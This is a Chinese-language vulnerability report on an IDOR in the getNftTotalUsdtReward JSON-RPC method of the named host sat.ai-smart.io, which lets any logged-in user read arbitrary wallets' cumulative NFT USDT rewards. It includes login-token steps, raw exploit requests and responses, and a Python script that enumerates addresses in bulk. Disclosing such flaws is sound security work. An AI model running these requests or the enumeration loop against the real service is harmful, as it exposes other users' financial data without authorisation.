# sat.ai-smart.io getNftTotalUsdtReward 参数地址 IDOR

## 结论
`POST /pledge/rpc/api` 的 JSON-RPC 方法 `getNftTotalUsdtReward` 虽然要求登录（Token+Address 双头），
但不校验 `params[0]` 里的地址与 Token 归属关系，直接以该地址为 key 查库，
返回任意第三方地址的「累计 NFT USDT 奖励」。

与同主机其它只读方法（`getRecommendRelation` / `getTeamNum` / `getBalanceOf` 等，
params 地址被忽略、只返回 token 对应地址的数据）形成明确对照：
这是**单方法的参数级校验缺失**，不是整站无鉴权。

## 影响
普通登录用户即可读取任意钱包地址的累计 NFT USDT 奖励数值；
批量遍历地址可还原全站收益排行 / 用户收益画像。不涉及资金划转与签名操作，故定 medium。

## 前置
1. 入口：`https://sat.ai-smart.io/pledge/rpc/api`（tokenV1）
2. 直连源站；有本机代理时加 `--noproxy '*'`，否则会拿到代理页/TLS 重置造成假阴性。
3. 任意一个有效登录态（无白名单）：
   - 自建 EVM 密钥对；
   - message = `"Sign this message to login SAIT." + exp`，exp = 当前秒 + 120；
   - EIP-191 `personal_sign` → JSON-RPC `method=getAddressToken`, `params=[address, signature, exp]`；
   - 返回 JWT（HS256，服务端 redis 台账，TTL 1800s）。
4. 请求头必须同时带 `Token: <JWT>` 与 `Address: <自己的地址>`；服务端强校验
   `Address 头 == token 内 address`，不一致直接 `-32001 address does not match token`。

## 复现

### 1) 越权读他人累计奖励
```
POST /pledge/rpc/api HTTP/2
Host: sat.ai-smart.io
Content-Type: application/json-rpc
Token: <自己有效 JWT>
Address: <自己的地址>

{"id":"1","jsonrpc":"2.0","method":"getNftTotalUsdtReward","params":["0x<他人地址，全小写>"]}
```
→ `HTTP/2 200 {"jsonrpc":"2.0","id":"1","result":10204.2629455343724093}`

### 2) 自读对照（同一 JWT）
```
{"id":"1","jsonrpc":"2.0","method":"getNftTotalUsdtReward","params":["<自己地址>"]}
```
→ `{"result":0}`（该账号无 NFT 奖励；换成有数据的自己地址则返回自己的值）

### 3) 负控组
| 变更 | 响应 | 说明 |
|---|---|---|
| 同一他人地址改为大写混写（如 `0x693E09D2…`） | `{"result":0}` | 按地址串**大小写敏感精确匹配**，证明是真实查库而非固定回显；复现时地址必须全小写 |
| 去掉 Token | `500 {"code":-32001,"message":"token invalid or expired"}` | 仍需登录态，不是零鉴权 |
| Address 头换成他人地址 | `{"code":-32001,"message":"address does not match token"}` | 头部绑定严格，缺口只在 params |
| 换 `sat-stake.ai-smart.io/pledge/rpc/api` | `404 {"code":-32601,"message":"method not found"}` | tokenV2 未实现该方法，仅 sat 生效 |

## 批量枚举（判断影响面用，注意限速）
```python
import requests
url = "https://<HOST>/pledge/rpc/api"
H = {"Content-Type": "application/json-rpc", "Token": TOKEN, "Address": MY_ADDR}
for addr in addr_list:                      # addr 必须 str.lower()
    r = requests.post(url, json={"id":"1","jsonrpc":"2.0",
                                 "method":"getNftTotalUsdtReward",
                                 "params":[addr]}, headers=H, timeout=10).json()
    print(addr, r.get("result"), r.get("error"))
```

## 判据
- 同 token 下返回值随 `params[0]` 变化，且他人地址非 0 / 自己地址为 0 → 参数地址未做归属校验，IDOR 成立。
- 返回值随地址而变化、且大小写不同的同一地址返回 0 → 真实查库，排除固定回显/缓存。
- 与同主机其它方法（params 地址被忽略）对照 → 定性为单方法参数级缺口，不是"整站无鉴权"。

## 失败常见原因
- 走本机代理 → 代理页 / TLS 重置，假阴性：加 `--noproxy '*'`。
- 没把地址转小写 → 返回 0，最容易被误判成"该地址无数据"。
- 缺 Address 头 / 与 token 不符 → `-32001`。这是双头绑定机制的正常表现，不代表 IDOR 不成立。
- Token 过期（1800s）→ `-32001 token invalid or expired`，重新签名换 token。
- 打到 `sat-stake` 或 `dev1` → `-32601 method not found` / 独立 token store，不要在镜像域上判负。